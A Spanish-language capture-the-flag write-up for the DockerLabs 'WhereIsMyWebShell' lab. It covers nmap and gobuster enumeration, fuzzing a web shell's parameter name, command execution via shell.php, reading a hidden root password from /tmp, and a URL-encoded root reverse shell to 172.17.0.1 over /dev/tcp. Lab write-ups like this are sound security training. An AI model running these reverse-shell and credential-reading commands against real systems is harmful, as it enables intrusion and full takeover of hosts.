# 🕵️ WhereIsMyWebShell (DockerLabs) — Writeup

> Procedimiento y comandos en el **mismo orden** que el write-up de referencia. Se explican banderas y se mantiene tu cambio de **wfuzz** (wordlist de dirbuster).

---

## 1) Verificar conectividad
*(En el write-up base solo se comprueba que la víctima responde; si quieres, puedes hacer un ping corto)*:
```bash
ping -c 4 172.17.0.2
```

---

## 2) Escaneo de puertos con Nmap
Comando del write-up base:
```bash
sudo nmap -p- -sCVS --min-rate=5000 -vvv -O -Pn -n 172.17.0.2
```
**Banderas:**
- `-p-`: todos los puertos TCP (1–65535).
- `-sCVS`: combinación usada en el base (**-sC** scripts NSE por defecto, **-sV** detección de versiones, **-sS** SYN scan).
- `--min-rate=5000`: envía ≥5000 paquetes/seg para acelerar.
- `-vvv`: verbosidad alta (salida detallada).
- `-O`: fingerprint de sistema operativo.
- `-Pn`: omite ping (trata host como up).
- `-n`: sin resolución DNS.
**Hallazgo:** puerto **80/tcp (HTTP)** abierto.

---

## 3) Enumeración de rutas con Gobuster
Comando del base:
```bash
gobuster dir -u http://172.17.0.2/ \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -x txt,html,php,py
```
**Banderas:**
- `dir`: modo de descubrimiento de directorios/archivos.
- `-u`: URL objetivo.
- `-w`: diccionario (dirbuster 2.3-medium).
- `-x`: prueba extensiones listadas.

**Resultados clave:**
- `/warning.html` → muestra un aviso con una **pista técnica**.
- `/shell.php` → página donde **existe un parámetro** que permite ejecutar comandos.

---

## 4) Descubrir el nombre del parámetro con Wfuzz
> **Tu ajuste:** usar **solo** el diccionario de dirbuster (no seclists).

Comando adaptado:
```bash
wfuzz -c --hl 0 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  "http://172.17.0.2/shell.php?FUZZ=whoami"
```
**Banderas:**
- `-c`: salida coloreada.
- `--hl 0`: oculta respuestas con 0 líneas (filtra ruido).
- `-w`: wordlist (tu diccionario).
- `FUZZ`: marcador sustituido por cada payload.

**Resultado:** el nombre del parámetro es **`parameter`**; con él hay **RCE**.

---

## 5) Probar RCE con el parámetro descubierto
Ejemplo mínimo:
```bash
curl "http://172.17.0.2/shell.php?parameter=whoami"
```
Confirma ejecución de comandos en el servidor.

---

## 6) Seguir la pista del warning (listar /tmp)
Según el base, el aviso lleva a mirar `/tmp`:
- Versión URL-encoded (igual que en el base):
```
http://172.17.0.2/shell.php?parameter=ls%20-a%20/tmp
```
Se encuentra **/tmp/.secret.txt**; luego:
```
http://172.17.0.2/shell.php?parameter=cat%20/tmp/.secret.txt
```
Devuelve la cadena **`contraseñaderoot123`** (posible password de root).

---

## 7) Preparar listener en el atacante
Comando del base:
```bash
sudo nc -nlvvp 444
```
**Banderas:**  
- `-n`: no DNS,  
- `-l`: escuchar,  
- `-vvp`: verbose y especificar puerto,  
- `444`: puerto local.

---

## 8) Lanzar reverse shell como root (usando el parámetro)
Enviar (URL-encoded) desde el navegador o curl:
```
http://172.17.0.2/shell.php?parameter=echo%20%27contrase%C3%B1aderoot123%27|su%20root%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F172.17.0.1%2F444%200%3E%261%22
```
*Decodificado* equivale a:
```bash
echo 'contraseñaderoot123' | su root -c "bash -i >& /dev/tcp/172.17.0.1/444 0>&1"
```
- `echo ... | su root -c "..."`: pasa la password a `su` para ejecutar el comando como **root**.
- `bash -i >& /dev/tcp/ATTACKER/444 0>&1`: redirige la shell de root al atacante en el puerto 444.
- La IP `172.17.0.1` corresponde al host atacante en la red docker (`docker0`).

---

## 9) Verificar en la shell recibida
En tu `nc`:
```bash
whoami
id
```
Debe mostrar:
```
root
uid=0(root) gid=0(root) groups=0(root)
```
